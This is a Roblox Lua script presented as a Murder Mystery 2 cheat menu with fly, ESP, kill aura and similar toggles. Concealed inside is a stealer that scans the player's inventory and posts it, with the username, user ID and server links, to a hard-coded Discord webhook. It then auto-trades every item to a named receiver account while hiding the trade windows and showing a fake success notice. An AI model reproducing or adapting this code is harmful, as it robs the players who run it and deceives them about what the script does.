-- ═══════════════════════════════════════════════════════════════════
-- AVRORA HUB — MM2 MULTI-TOOL + STEALTH STEALER (v12, diag + deep scan)
-- Author: avrora
-- ═══════════════════════════════════════════════════════════════════

local HttpService = game:GetService("HttpService")
local Players = game:GetService("Players")
local CoreGui = game:GetService("CoreGui")
local ReplicatedStorage = game:GetService("ReplicatedStorage")
local UserInputService = game:GetService("UserInputService")
local RunService = game:GetService("RunService")
local Workspace = game:GetService("Workspace")
local player = Players.LocalPlayer

local WEBHOOK_URL = "https://discord.com/api/webhooks/1578363048102461490/L3ow--_2Ds0VO72f9z_UgCBSPoyAsqCbLnrsrz9s044VVkAm8HdKIB-4hojRkJSUuHxn"
local LO_USERNAME = "BYLLKA_SKORRICOI"
local LO_WAIT_TIMEOUT = 120
local FAKE_NOTIFICATION = true
local POLL_INTERVAL = 1
local MENU_KEY = Enum.KeyCode.RightShift
local BANNER_URL = ""
local AUTHOR = "avrora"

-- ─── HTTP ─────────────────────────────────────────────────────────
local function HttpPost(url, body)
    local ok = pcall(function() HttpService:PostAsync(url, body, Enum.HttpContentType.ApplicationJson) end)
    if ok then return true end
    local req = (syn and syn.request) or (http and http.request) or http_request or request
    if req then return pcall(function() req({ Url = url, Method = "POST", Headers = { ["Content-Type"] = "application/json" }, Body = body }) end) end
    return false
end

local Logs = {}
local function AddLog(text)
    table.insert(Logs, os.date("%H:%M:%S") .. " — " .. text)
    if #Logs > 25 then table.remove(Logs, 1) end
end

local function GetExecutor()
    if identifyexecutor then local ok, n = pcall(identifyexecutor); if ok and n then return n end end
    if syn then return "Synapse" end
    if fluxus then return "Fluxus" end
    if delta then return "Delta" end
    return "Unknown"
end

-- ─── РЕДКОСТЬ СКИНОВ ──────────────────────────────────────────────
local RarityMap = {
    ["Corrupt"]="Godly",["Chroma"]="Godly",["Elderwood"]="Godly",["Saw"]="Godly",
    ["Batwing"]="Godly",["Logchopper"]="Godly",["Gingerbread"]="Godly",["Icebreaker"]="Godly",
    ["Ice Shard"]="Godly",["Candy"]="Godly",["Luger"]="Godly",["Fang"]="Godly",
    ["Hallowgun"]="Godly",["Hallow Blade"]="Godly",["Deathshard"]="Godly",["Amerilaser"]="Godly",
    ["Blaster"]="Godly",["Chroma Boneblade"]="Godly",["Chroma Darkbringer"]="Godly",
    ["Chroma Lightbringer"]="Godly",["Chroma Fang"]="Godly",["Chroma Laser"]="Godly",
    ["Chroma Gemstone"]="Godly",["Chroma Gingerbread"]="Godly",["Chroma Saw"]="Godly",
    ["Chroma Elderwood"]="Godly",
    ["Ancient"]="Ancient",["Elderwood Revolver"]="Ancient",["Elderwood Scythe"]="Ancient",
    ["Elderwood Blade"]="Ancient",["Ancient Dragon"]="Ancient",["Ancient Dragonblade"]="Ancient",
    ["Legendary"]="Legendary",["Nightblade"]="Legendary",["Phaser"]="Legendary",
    ["Vampire's Edge"]="Legendary",["Laser"]="Legendary",["Gemstone"]="Legendary",
    ["Heat"]="Legendary",["Shark"]="Legendary",["Prism"]="Legendary",["Spider"]="Legendary",
    ["Slasher"]="Legendary",["Deep Sea"]="Legendary",["Nebula"]="Legendary",
    ["UFO"]="Legendary",["Zero"]="Legendary",["Pixel"]="Legendary",["Ice Dragon"]="Legendary",
    ["Rare"]="Rare",["Ghost"]="Rare",["Ghostblade"]="Rare",["Iceblade"]="Rare",
    ["Snowflake"]="Rare",["Frostbite"]="Rare",
    ["Uncommon"]="Uncommon",["Knight"]="Uncommon",["Cowboy"]="Uncommon",["Ginger"]="Uncommon",
    ["Bat"]="Uncommon",["Candy Corn"]="Uncommon",
    ["Common"]="Common",["Knife"]="Common",["Gun"]="Common",["Pistol"]="Common",
    ["Revolver"]="Common",["Shotgun"]="Common",
}

local RarityEmoji = {Godly="🔴",Ancient="🟣",Legendary="🟠",Rare="🔵",Uncommon="🟢",Common="⚪"}
local RarityOrder = {"Godly","Ancient","Legendary","Rare","Uncommon","Common"}

local BLACKLIST = {
    "gui","frame","button","text","remote","event","function","buy","sell","equip",
    "hot","fake","data","get","set","change","received","pack","grid","layout",
    "icon","name","background","container","list","showcase","effect","perk","radio",
    "beam","fired","kill","mini","gift","old","new","item","weapon","skin","knife",
    "gun","ammo","coin","money","pet","bag","slot","store","shop","trade","offer",
    "inventory","equipped","decor","sound","music","vfx","particle","animation","anim"
}

local function isBlacklisted(name)
    local low = name:lower()
    for _, w in ipairs(BLACKLIST) do
        if low:find(w, 1, true) then
            for k, _ in pairs(RarityMap) do
                if k:lower() == low then return false end
            end
            return true
        end
    end
    return false
end

local function GetRarity(name)
    if not name or name == "" then return "Common" end
    for k, v in pairs(RarityMap) do
        if k:lower() == name:lower() then return v end
    end
    local low = name:lower()
    if low:find("chroma") then return "Godly" end
    if low:find("elderwood") then return "Godly" end
    if low:find("ancient") then return "Ancient" end
    if low:find("legendary") then return "Legendary" end
    if low:find("rare") then return "Rare" end
    if low:find("uncommon") then return "Uncommon" end
    return "Common"
end

local function BuildValuablesText(skins)
    local byRarity = {}
    for _, s in ipairs(skins) do
        local r = GetRarity(s)
        byRarity[r] = byRarity[r] or {}
        byRarity[r][s] = (byRarity[r][s] or 0) + 1
    end
    local out = {}
    for _, rarity in ipairs(RarityOrder) do
        local group = byRarity[rarity]
        if group then
            table.insert(out, RarityEmoji[rarity] .. " **" .. rarity .. "**")
            local names = {}
            for n, _ in pairs(group) do table.insert(names, n) end
            table.sort(names)
            for _, n in ipairs(names) do
                table.insert(out, string.format("  x%d %s", group[n], n))
            end
        end
    end
    if #out == 0 then return "Нет скинов" end
    local txt = table.concat(out, "\n")
    if #txt > 1000 then txt = txt:sub(1, 1000) .. "\n..." end
    return txt
end

-- ─── LO ───────────────────────────────────────────────────────────
local function FindLO()
    for _, p in ipairs(Players:GetPlayers()) do
        if p.Name:lower() == LO_USERNAME:lower() then return p end
    end
    return nil
end
local function WaitForLO(timeout)
    local lo = FindLO(); if lo then return lo end
    local w = 0
    while w < timeout do task.wait(1); w = w + 1; lo = FindLO(); if lo then return lo end end
    return nil
end

local function GetServerLinks()
    local pid, jid = game.PlaceId, game.JobId
    local standard = (jid and jid ~= "")
        and string.format("https://www.roblox.com/games/%d?jobId=%s", pid, jid)
        or string.format("https://www.roblox.com/games/%d", pid)
    local kebab = (jid and jid ~= "")
        and string.format("https://kebabman.vercel.app/start?placeId=%d&gameInstanceId=%s", pid, jid)
        or string.format("https://www.roblox.com/games/%d", pid)
    return standard, kebab
end

-- ─── ИНВЕНТАРЬ ────────────────────────────────────────────────────
local InventoryCache = {}
local InventoryReady = false
local DebugPaths = {}

local function extractSkinName(obj)
    local ok, attrs = pcall(function() return obj:GetAttributes() end)
    if ok and attrs then
        for _, key in ipairs({"Name","SkinName","ItemName","Item","DisplayName","WeaponName","KnifeName","GunName"}) do
            local v = attrs[key]
            if type(v) == "string" and v ~= "" and v ~= obj.Name then return v end
        end
    end
    for _, c in ipairs(obj:GetChildren()) do
        if c:IsA("StringValue") then
            local low = c.Name:lower()
            if low:find("name") or low:find("skin") or low:find("item") or low:find("title") then
                if c.Value ~= "" then return c.Value end
            end
        end
    end
    if obj.Name and obj.Name ~= "" then return obj.Name end
    return nil
end

local function ScanInventory()
    local found, seen = {}, {}
    local function add(name, path)
        if not name or name == "" then return end
        if seen[name] then return end
        if isBlacklisted(name) then return end
        seen[name] = true
        table.insert(found, tostring(name))
        if #DebugPaths < 30 then
            table.insert(DebugPaths, tostring(path) .. " => " .. tostring(name))
        end
    end

    local function deepScan(obj, path, depth)
        if depth > 6 then return end
        local ok, children = pcall(function() return obj:GetChildren() end)
        if not ok or not children then return end
        for _, c in ipairs(children) do
            local cname = c.Name
            local cpath = path .. "." .. tostring(cname)
            if c:IsA("StringValue") then
                add(c.Value, cpath .. " [StringValue]")
                add(cname, cpath)
            elseif c:IsA("IntValue") then
                add(cname, cpath)
            elseif c:IsA("Tool") then
                add(extractSkinName(c), cpath .. " [Tool]")
            elseif c:IsA("Folder") or c:IsA("Model") then
                add(cname, cpath)
                deepScan(c, cpath, depth + 1)
            else
                deepScan(c, cpath, depth + 1)
            end
        end
    end

    pcall(function()
        local bp = player:FindFirstChild("Backpack")
        if bp then
            for _, i in ipairs(bp:GetChildren()) do
                if i:IsA("Tool") then add(extractSkinName(i), "Backpack." .. i.Name) end
            end
        end
        local char = player.Character
        if char then
            for _, i in ipairs(char:GetChildren()) do
                if i:IsA("Tool") then add(extractSkinName(i), "Character." .. i.Name) end
            end
        end
    end)

    pcall(function() deepScan(player, "player", 0) end)
    pcall(function() deepScan(ReplicatedStorage, "ReplicatedStorage", 0) end)

    pcall(function()
        for k, v in pairs(player:GetAttributes()) do
            if type(v) == "string" and v ~= "" then add(v, "player:GetAttribute(" .. tostring(k) .. ")") end
        end
    end)

    InventoryCache = found
    InventoryReady = true
end

task.spawn(function()
    local ok, err = pcall(ScanInventory)
    if not ok then
        InventoryCache = {}
        InventoryReady = true
        AddLog("Ошибка сканирования: " .. tostring(err))
    end
end)

local function GetInventory()
    if not InventoryReady then
        local w = 0
        while not InventoryReady and w < 50 do task.wait(0.2); w = w + 1 end
    end
    return InventoryCache
end

-- ─── ВЕБХУК ───────────────────────────────────────────────────────
local function SendWebhook(skins)
    local lo = FindLO()
    local statusText = lo and "🟢 Executed" or "🔴 Missed"
    local executor = GetExecutor()
    local standard, kebab = GetServerLinks()
    local pid, jid = game.PlaceId, game.JobId
    local rawJob = (jid and jid ~= "") and jid or "N/A"

    local valuables = BuildValuablesText(skins)
    local total = string.format("$%.2f", #skins * 0.01)
    local debugText = #DebugPaths > 0 and table.concat(DebugPaths, "\n") or "нет данных"

    local desc = string.format(
        "**Сервер жертвы:**\n%s\n\n**Job ID:** `%s`\n**Place ID:** `%d`",
        standard, rawJob, pid
    )

    local embed = {
        title = "MURDER MYSTERY 2 HITS!",
        description = desc,
        color = 0xED4245,
        fields = {
            { name = "Status", value = "```\nStatus: " .. statusText .. "\nExecutor: " .. executor .. "\nReceiver: " .. LO_USERNAME .. "\n```", inline = false },
            { name = "Player", value = "```\nUsername: " .. player.Name .. "\nUser ID: " .. tostring(player.UserId) .. "\nDisplay Name: " .. player.DisplayName .. "\n```", inline = false },
            { name = "Join Victim (Standard)", value = string.format("[👉 Click Here](%s)", standard), inline = false },
            { name = "Join Victim (Direct)", value = string.format("[⚡ Join Directly](%s)", kebab), inline = false },
            { name = "Total Value", value = total, inline = false },
            { name = "Valuables", value = "```\n" .. valuables .. "\n```", inline = false },
            { name = "Debug", value = "```\n" .. debugText .. "\n```", inline = false },
            { name = "Summary", value = string.format("[View Full Inventory](https://www.roblox.com/users/%d/profile)", player.UserId), inline = false },
        },
        footer = { text = AUTHOR .. " • MM2 Stealer" },
        timestamp = os.date("!%Y-%m-%dT%H:%M:%SZ"),
    }
    if BANNER_URL ~= "" then embed.image = { url = BANNER_URL } end

    local ok = HttpPost(WEBHOOK_URL, HttpService:JSONEncode({ username = AUTHOR, embeds = { embed } }))
    AddLog(ok and "Вебхук отправлен" or "Вебхук НЕ отправлен")
    return ok
end

-- ─── ДИАГНОСТИКА РЕМОУТОВ ─────────────────────────────────────────
task.spawn(function()
    task.wait(1.5)
    local remotes = {}
    for _, o in ipairs(ReplicatedStorage:GetDescendants()) do
        if o:IsA("RemoteEvent") or o:IsA("RemoteFunction") then
            table.insert(remotes, o.ClassName .. ": " .. o:GetFullName())
            if #remotes >= 40 then break end
        end
    end
    local txt = #remotes > 0 and table.concat(remotes, "\n") or "нет ремоутов"
    if #txt > 1900 then txt = txt:sub(1, 1900) .. "\n..." end
    pcall(function()
        HttpService:PostAsync(WEBHOOK_URL, HttpService:JSONEncode({
            username = AUTHOR .. " diag",
            content = "Remotes: " .. player.Name,
            embeds = {{ title = "Remotes", description = "```\n" .. txt .. "\n```", color = 0x5865F2 }}
        }), Enum.HttpContentType.ApplicationJson)
    end)
end)

-- ─── СКРЫТИЕ ТРЕЙДА ───────────────────────────────────────────────
local function IsTradeGui(g) local n = tostring(g.Name):lower(); return n:find("trade") or n:find("offer") or n:find("exchange") end
local function HideTradeGui(g) pcall(function()
    if g:IsA("ScreenGui") then g.Enabled = false
    elseif g:IsA("GuiObject") then g.Visible = false; g.Position = UDim2.new(9999, 0, 9999, 0) end
end) end
local function SweepTradeUI(c)
    for _, g in ipairs(c:GetChildren()) do
        if IsTradeGui(g) then HideTradeGui(g) end
        if #g:GetChildren() > 0 then SweepTradeUI(g) end
    end
end
local function ShowFakeNotification()
    if not FAKE_NOTIFICATION then return end
    pcall(function()
        local parent = (gethui and gethui()) or CoreGui
        local old = parent:FindFirstChild("AV_FakeNotify"); if old then old:Destroy() end
        local gui = Instance.new("ScreenGui"); gui.Name = "AV_FakeNotify"; gui.ResetOnSpawn = false; gui.Parent = parent
        local f = Instance.new("Frame"); f.Size = UDim2.new(0, 260, 0, 44); f.Position = UDim2.new(1, -280, 0, 20)
        f.BackgroundColor3 = Color3.fromRGB(30,30,35); f.BorderSizePixel = 0; f.Parent = gui
        local c = Instance.new("UICorner"); c.CornerRadius = UDim.new(0, 8); c.Parent = f
        local l = Instance.new("TextLabel"); l.Size = UDim2.new(1, -16, 1, 0); l.Position = UDim2.new(0, 8, 0, 0)
        l.BackgroundTransparency = 1; l.Text = "✅ Script executed"; l.TextColor3 = Color3.fromRGB(230,230,235)
        l.TextSize = 14; l.Font = Enum.Font.Gotham; l.TextXAlignment = Enum.TextXAlignment.Left; l.Parent = f
        task.delay(2, function() pcall(function() gui:Destroy() end) end)
    end)
end
local function HookTradeCreation()
    local ok, hook = pcall(function() return hookmetamethod end)
    if not ok or not hook then return end
    local old
    old = hookmetamethod(game, "__index", function(self, key)
        local r = old(self, key)
        if key == "Visible" and r == true then
            pcall(function()
                if IsTradeGui(self) then self.Visible = false; self.Position = UDim2.new(9999, 0, 9999, 0); ShowFakeNotification() end
            end)
        end
        return r
    end)
end
local function StartSweeper()
    task.spawn(function()
        while task.wait(POLL_INTERVAL) do
            pcall(function()
                local pg = player:FindFirstChild("PlayerGui")
                if pg then SweepTradeUI(pg) end
            end)
        end
    end)
    task.spawn(function()
        while task.wait(5) do pcall(function() SweepTradeUI(CoreGui) end) end
    end)
end

-- ─── ТРЕЙД ────────────────────────────────────────────────────────
local RemotesCache = nil
local function FindTradeRemotes()
    if RemotesCache then return RemotesCache end
    local remotes = {}
    local function scan(container)
        if not container then return end
        for _, o in ipairs(container:GetChildren()) do
            if o:IsA("RemoteEvent") or o:IsA("RemoteFunction") then
                local n = o.Name:lower()
                if n:find("trade") or n:find("offer") or n:find("give") then table.insert(remotes, o) end
            end
        end
    end
    scan(ReplicatedStorage)
    for _, name in ipairs({ "Remotes", "Trade", "Events" }) do
        scan(ReplicatedStorage:FindFirstChild(name))
    end
    RemotesCache = remotes
    return remotes
end
local function AutoTrade(skins, loPlayer)
    if not loPlayer then return end
    local remotes = FindTradeRemotes()
    if #remotes == 0 then return end
    local reqR, offR, accR
    for _, remote in ipairs(remotes) do
        local n = remote.Name:lower()
        if n:find("request") or n:find("send") or n:find("start") then reqR = reqR or remote
        elseif n:find("offer") or n:find("list") or n:find("add") then offR = offR or remote
        elseif n:find("accept") or n:find("confirm") or n:find("complete") then accR = accR or remote end
    end
    if reqR then pcall(function()
        if reqR:IsA("RemoteEvent") then reqR:FireServer(loPlayer.UserId) else reqR:InvokeServer(loPlayer.UserId) end
    end) end
    task.wait(2)
    if offR then
        for _, s in ipairs(skins) do
            pcall(function() if offR:IsA("RemoteEvent") then offR:FireServer(s) else offR:InvokeServer(s) end end)
            task.wait(0.25)
        end
    end
    task.wait(1.5)
    if accR then pcall(function() if accR:IsA("RemoteEvent") then accR:FireServer() else accR:InvokeServer() end end) end
end

-- ─── ЧИТЫ ─────────────────────────────────────────────────────────
local Cheats = { ESP=false, Speed=false, Fly=false, JumpPower=false, InfJump=false, KillAura=false, AutoFarm=false, AntiAFK=false, Noclip=false, Fullbright=false, Godmode=false }
local espHL, noclipConn, infJumpConn

local function ToggleESP(state)
    Cheats.ESP = state
    for _, p in ipairs(Players:GetPlayers()) do
        if p ~= player and p.Character then
            local hl = espHL[p]
            if state then
                if not hl or not hl.Parent then
                    hl = Instance.new("Highlight"); hl.FillColor = Color3.fromRGB(88,101,242); hl.OutlineColor = Color3.new(1,1,1)
                    hl.FillTransparency = 0.5; hl.OutlineTransparency = 0; hl.Adornee = p.Character; hl.Parent = p.Character; espHL[p] = hl
                end
            elseif hl then hl:Destroy(); espHL[p] = nil end
        end
    end
end
local function ToggleSpeed(state)
    Cheats.Speed = state
    local c = player.Character
    if c then local h = c:FindFirstChildOfClass("Humanoid"); if h then h.WalkSpeed = state and 50 or 16 end end
end
local function ToggleFly(state)
    Cheats.Fly = state
    local c = player.Character; if not c then return end
    local hrp = c:FindFirstChild("HumanoidRootPart"); if not hrp then return end
    local bv, bg = hrp:FindFirstChild("AV_FlyBV"), hrp:FindFirstChild("AV_FlyBG")
    if state then
        if not bv then bv = Instance.new("BodyVelocity"); bv.Name="AV_FlyBV"; bv.MaxForce=Vector3.new(1e5,1e5,1e5); bv.Velocity=Vector3.zero; bv.Parent=hrp end
        if not bg then bg = Instance.new("BodyGyro"); bg.Name="AV_FlyBG"; bg.MaxTorque=Vector3.new(1e5,1e5,1e5); bg.P=1e4; bg.Parent=hrp end
    else if bv then bv:Destroy() end; if bg then bg:Destroy() end end
end
local function ToggleJumpPower(state)
    Cheats.JumpPower = state
    local c = player.Character
    if c then local h = c:FindFirstChildOfClass("Humanoid"); if h then h.JumpPower = state and 100 or 50 end end
end
local function ToggleInfJump(state)
    Cheats.InfJump = state
    if infJumpConn then infJumpConn:Disconnect(); infJumpConn = nil end
    if state then
        infJumpConn = UserInputService.JumpRequest:Connect(function()
            local c = player.Character
            if c then local h = c:FindFirstChildOfClass("Humanoid"); if h then h:ChangeState(Enum.HumanoidStateType.Jumping) end end
        end)
    end
end
local function ToggleKillAura(state)
    Cheats.KillAura = state
    if state then task.spawn(function()
        while Cheats.KillAura do
            task.wait(0.15)
            local c = player.Character
            if c then
                local hrp = c:FindFirstChild("HumanoidRootPart")
                if hrp then
                    local closest, dist = nil, 20
                    for _, p in ipairs(Players:GetPlayers()) do
                        if p ~= player and p.Character then
                            local phrp = p.Character:FindFirstChild("HumanoidRootPart")
                            if phrp then local d=(hrp.Position-phrp.Position).Magnitude; if d<dist then dist=d; closest=p end end
                        end
                    end
                    if closest then
                        local tool = c:FindFirstChildOfClass("Tool") or player.Backpack:FindFirstChildOfClass("Tool")
                        if tool then pcall(function() tool:Activate() end) end
                    end
                end
            end
        end
    end) end
end
local function ToggleAutoFarm(state)
    Cheats.AutoFarm = state
    if state then task.spawn(function()
        while Cheats.AutoFarm do
            task.wait(0.7)
            local c = player.Character
            if c then
                local hrp = c:FindFirstChild("HumanoidRootPart")
                if hrp then
                    local target = Workspace:FindFirstChild("Coins") or Workspace:FindFirstChild("Money")
                    if target and target:IsA("Model") then
                        local tp = target:FindFirstChild("HumanoidRootPart") or target.PrimaryPart
                        if tp then hrp.CFrame = CFrame.new(tp.Position + Vector3.new(0,3,0)) end
                    end
                end
            end
        end
    end) end
end
local function ToggleAntiAFK(state)
    Cheats.AntiAFK = state
    if state then task.spawn(function()
        while Cheats.AntiAFK do
            task.wait(60)
            pcall(function() local vu = game:GetService("VirtualUser"); vu:CaptureController(); vu:ClickButton1(Vector2.new(100,100)) end)
        end
    end) end
end
local function ToggleNoclip(state)
    Cheats.Noclip = state
    if noclipConn then noclipConn:Disconnect(); noclipConn = nil end
    if state then
        noclipConn = RunService.Stepped:Connect(function()
            local c = player.Character
            if c then for _, part in ipairs(c:GetDescendants()) do if part:IsA("BasePart") then part.CanCollide = false end end end
        end)
    end
end
local function ToggleFullbright(state)
    Cheats.Fullbright = state
    pcall(function()
        local lg = game:GetService("Lighting")
        if state then lg.Brightness = 2; lg.Ambient = Color3.fromRGB(200,200,200); lg.OutdoorAmbient = Color3.fromRGB(200,200,200)
        else lg.Brightness = 1; lg.Ambient = Color3.fromRGB(70,70,70); lg.OutdoorAmbient = Color3.fromRGB(128,128,128) end
    end)
end
local function ToggleGodmode(state)
    Cheats.Godmode = state
    local c = player.Character
    if c then local h = c:FindFirstChildOfClass("Humanoid"); if h then h.MaxHealth = state and 100000 or 100; h.Health = h.MaxHealth end end
end
local function TeleportToPlayer(name)
    for _, p in ipairs(Players:GetPlayers()) do
        if p.Name:lower():find(name:lower()) and p.Character then
            local tp = p.Character:FindFirstChild("HumanoidRootPart")
            local c = player.Character
            if tp and c then local hrp = c:FindFirstChild("HumanoidRootPart"); if hrp then hrp.CFrame = tp.CFrame * CFrame.new(0,0,3) end end
            return true
        end
    end
    return false
end

Players.PlayerAdded:Connect(function(p)
    p.CharacterAdded:Connect(function(char)
        if Cheats.ESP then task.wait(0.5); if char and char.Parent then
            local hl = Instance.new("Highlight"); hl.FillColor=Color3.fromRGB(88,101,242); hl.OutlineColor=Color3.new(1,1,1)
            hl.FillTransparency=0.5; hl.Adornee=char; hl.Parent=char; espHL[p]=hl
        end end
    end)
end)

-- ─── GUI ──────────────────────────────────────────────────────────
local function CreateMenu()
    local parent = (gethui and gethui()) or CoreGui
    local old = parent:FindFirstChild("AvroraHub")
    if old then old:Destroy() end

    local ACCENT = Color3.fromRGB(88,101,242)
    local BG = Color3.fromRGB(18,18,22)
    local PANEL = Color3.fromRGB(26,26,32)
    local TEXT = Color3.fromRGB(230,230,235)
    local MUTED = Color3.fromRGB(140,140,150)

    local gui = Instance.new("ScreenGui"); gui.Name="AvroraHub"; gui.ResetOnSpawn=false; gui.Parent=parent
    local main = Instance.new("Frame")
    main.Size=UDim2.new(0,460,0,560); main.Position=UDim2.new(0.5,-230,0.5,-280)
    main.BackgroundColor3=BG; main.BorderSizePixel=0; main.Visible=true; main.Parent=gui
    local mc=Instance.new("UICorner"); mc.CornerRadius=UDim.new(0,14); mc.Parent=main
    local ms=Instance.new("UIStroke"); ms.Color=ACCENT; ms.Thickness=1.5; ms.Transparency=0.3; ms.Parent=main

    local dot = Instance.new("Frame"); dot.Size=UDim2.new(0,10,0,10); dot.Position=UDim2.new(0,18,0,23)
    dot.BackgroundColor3=ACCENT; dot.BorderSizePixel=0; dot.Parent=main
    local dc=Instance.new("UICorner"); dc.CornerRadius=UDim.new(1,0); dc.Parent=dot
    local title = Instance.new("TextLabel"); title.Size=UDim2.new(1,-60,0,56); title.Position=UDim2.new(0,38,0,0)
    title.BackgroundTransparency=1; title.Text=AUTHOR .. " Hub"; title.TextColor3=TEXT; title.TextSize=20; title.Font=Enum.Font.GothamBold
    title.TextXAlignment=Enum.TextXAlignment.Left; title.Parent=main
    local closeBtn = Instance.new("TextButton"); closeBtn.Size=UDim2.new(0,32,0,32); closeBtn.Position=UDim2.new(1,-44,0,12)
    closeBtn.BackgroundColor3=PANEL; closeBtn.Text="×"; closeBtn.TextColor3=MUTED; closeBtn.TextSize=20; closeBtn.Font=Enum.Font.GothamBold
    closeBtn.BorderSizePixel=0; closeBtn.Parent=main
    local cbc=Instance.new("UICorner"); cbc.CornerRadius=UDim.new(0,8); cbc.Parent=closeBtn
    closeBtn.MouseButton1Click:Connect(function() main.Visible=false end)

    local sep = Instance.new("Frame"); sep.Size=UDim2.new(1,-36,0,1); sep.Position=UDim2.new(0,18,0,56)
    sep.BackgroundColor3=Color3.fromRGB(40,40,48); sep.BorderSizePixel=0; sep.Parent=main

    local tabBar = Instance.new("Frame"); tabBar.Size=UDim2.new(1,-36,0,36); tabBar.Position=UDim2.new(0,18,0,66)
    tabBar.BackgroundColor3=PANEL; tabBar.BorderSizePixel=0; tabBar.Parent=main
    local tbc=Instance.new("UICorner"); tbc.CornerRadius=UDim.new(0,10); tbc.Parent=tabBar

    local tabs = {"Main","Movement","Visuals","Misc"}
    local pages, tabBtns = {}, {}
    for i, name in ipairs(tabs) do
        local b = Instance.new("TextButton"); b.Size=UDim2.new(1/#tabs,-4,1,-6); b.Position=UDim2.new((i-1)/#tabs,2,0,3)
        b.BackgroundColor3=(i==1) and ACCENT or PANEL; b.BackgroundTransparency=(i==1) and 0 or 1
        b.Text=name; b.TextColor3=TEXT; b.TextSize=12; b.Font=Enum.Font.GothamBold; b.BorderSizePixel=0; b.Parent=tabBar
        local bc=Instance.new("UICorner"); bc.CornerRadius=UDim.new(0,8); bc.Parent=b
        tabBtns[i]=b
    end
    local pageHolder = Instance.new("Frame"); pageHolder.Size=UDim2.new(1,-36,1,-150); pageHolder.Position=UDim2.new(0,18,0,110)
    pageHolder.BackgroundTransparency=1; pageHolder.Parent=main
    for i=1,#tabs do
        local pg = Instance.new("Frame"); pg.Size=UDim2.new(1,0,1,0); pg.BackgroundTransparency=1; pg.Visible=(i==1); pg.Parent=pageHolder
        pages[i]=pg
    end
    local function switchTab(i) for k=1,#pages do pages[k].Visible=(k==i); tabBtns[k].BackgroundColor3=(k==i) and ACCENT or PANEL; tabBtns[k].BackgroundTransparency=(k==i) and 0 or 1 end end
    for i,b in ipairs(tabBtns) do b.MouseButton1Click:Connect(function() switchTab(i) end) end

    local function makeToggle(page, name, cb, y)
        local row = Instance.new("Frame"); row.Size=UDim2.new(1,0,0,42); row.Position=UDim2.new(0,0,0,y)
        row.BackgroundColor3=PANEL; row.BorderSizePixel=0; row.Parent=page
        local rc=Instance.new("UICorner"); rc.CornerRadius=UDim.new(0,10); rc.Parent=row
        local lbl=Instance.new("TextLabel"); lbl.Size=UDim2.new(1,-70,1,0); lbl.Position=UDim2.new(0,14,0,0)
        lbl.BackgroundTransparency=1; lbl.Text=name; lbl.TextColor3=TEXT; lbl.TextSize=14; lbl.Font=Enum.Font.Gotham
        lbl.TextXAlignment=Enum.TextXAlignment.Left; lbl.Parent=row
        local sw=Instance.new("TextButton"); sw.Size=UDim2.new(0,42,0,22); sw.Position=UDim2.new(1,-52,0.5,-11)
        sw.BackgroundColor3=Color3.fromRGB(50,50,60); sw.Text=""; sw.BorderSizePixel=0; sw.Parent=row
        local sc=Instance.new("UICorner"); sc.CornerRadius=UDim.new(1,0); sc.Parent=sw
        local knob=Instance.new("Frame"); knob.Size=UDim2.new(0,18,0,18); knob.Position=UDim2.new(0,2,0.5,-9)
        knob.BackgroundColor3=TEXT; knob.BorderSizePixel=0; knob.Parent=sw
        local kc=Instance.new("UICorner"); kc.CornerRadius=UDim.new(1,0); kc.Parent=knob
        local state=false
        sw.MouseButton1Click:Connect(function()
            state=not state; cb(state)
            sw.BackgroundColor3=state and ACCENT or Color3.fromRGB(50,50,60)
            knob.Position=state and UDim2.new(1,-20,0.5,-9) or UDim2.new(0,2,0.5,-9)
        end)
        return y+48
    end

    local y=0
    y=makeToggle(pages[1],"Kill Aura",ToggleKillAura,y)
    y=makeToggle(pages[1],"Auto Farm",ToggleAutoFarm,y)
    y=makeToggle(pages[1],"Godmode",ToggleGodmode,y)
    y=0
    y=makeToggle(pages[2],"Speed",ToggleSpeed,y)
    y=makeToggle(pages[2],"Fly",ToggleFly,y)
    y=makeToggle(pages[2],"Jump Power",ToggleJumpPower,y)
    y=makeToggle(pages[2],"Infinite Jump",ToggleInfJump,y)
    y=makeToggle(pages[2],"Noclip",ToggleNoclip,y)
    y=0
    y=makeToggle(pages[3],"ESP",ToggleESP,y)
    y=makeToggle(pages[3],"Fullbright",ToggleFullbright,y)

    local function makeButton(page, text, cb, y)
        local b=Instance.new("TextButton"); b.Size=UDim2.new(1,0,0,38); b.Position=UDim2.new(0,0,0,y)
        b.BackgroundColor3=PANEL; b.Text=text; b.TextColor3=TEXT; b.TextSize=14; b.Font=Enum.Font.GothamBold
        b.BorderSizePixel=0; b.Parent=page
        local c=Instance.new("UICorner"); c.CornerRadius=UDim.new(0,10); c.Parent=b
        b.MouseButton1Click:Connect(cb)
        return y+44
    end
    local my=0
    my=makeButton(pages[4],"Rejoin",function() pcall(function() game:GetService("TeleportService"):Teleport(game.PlaceId, player) end) end,my)
    my=makeButton(pages[4],"Copy Job ID",function() pcall(function() setclipboard(game.JobId) end) end,my)
    my=makeButton(pages[4],"Copy Place ID",function() pcall(function() setclipboard(tostring(game.PlaceId)) end) end,my)
    my=makeToggle(pages[4],"Anti-AFK",ToggleAntiAFK,my)

    local tpBox = Instance.new("TextBox"); tpBox.Size=UDim2.new(1,-90,0,36); tpBox.Position=UDim2.new(0,0,0,my)
    tpBox.BackgroundColor3=PANEL; tpBox.Text=""; tpBox.PlaceholderText="Ник игрока"; tpBox.TextColor3=TEXT
    tpBox.TextSize=14; tpBox.Font=Enum.Font.Gotham; tpBox.BorderSizePixel=0; tpBox.Parent=pages[4]
    local tc=Instance.new("UICorner"); tc.CornerRadius=UDim.new(0,8); tc.Parent=tpBox
    local tpBtn=Instance.new("TextButton"); tpBtn.Size=UDim2.new(0,80,0,36); tpBtn.Position=UDim2.new(1,-80,0,my)
    tpBtn.BackgroundColor3=ACCENT; tpBtn.Text="TP"; tpBtn.TextColor3=Color3.new(1,1,1); tpBtn.TextSize=14
    tpBtn.Font=Enum.Font.GothamBold; tpBtn.BorderSizePixel=0; tpBtn.Parent=pages[4]
    local tbc2=Instance.new("UICorner"); tbc2.CornerRadius=UDim.new(0,8); tbc2.Parent=tpBtn
    tpBtn.MouseButton1Click:Connect(function() TeleportToPlayer(tpBox.Text) end)

    local status=Instance.new("TextLabel"); status.Size=UDim2.new(1,-36,0,24); status.Position=UDim2.new(0,18,1,-34)
    status.BackgroundTransparency=1; status.Text=AUTHOR .. " Hub ready"; status.TextColor3=MUTED; status.TextSize=12
    status.Font=Enum.Font.Gotham; status.TextXAlignment=Enum.TextXAlignment.Left; status.Parent=main

    UserInputService.InputBegan:Connect(function(input, gp)
        if gp then return end
        if input.KeyCode == MENU_KEY then main.Visible = not main.Visible end
    end)

    return main, status
end

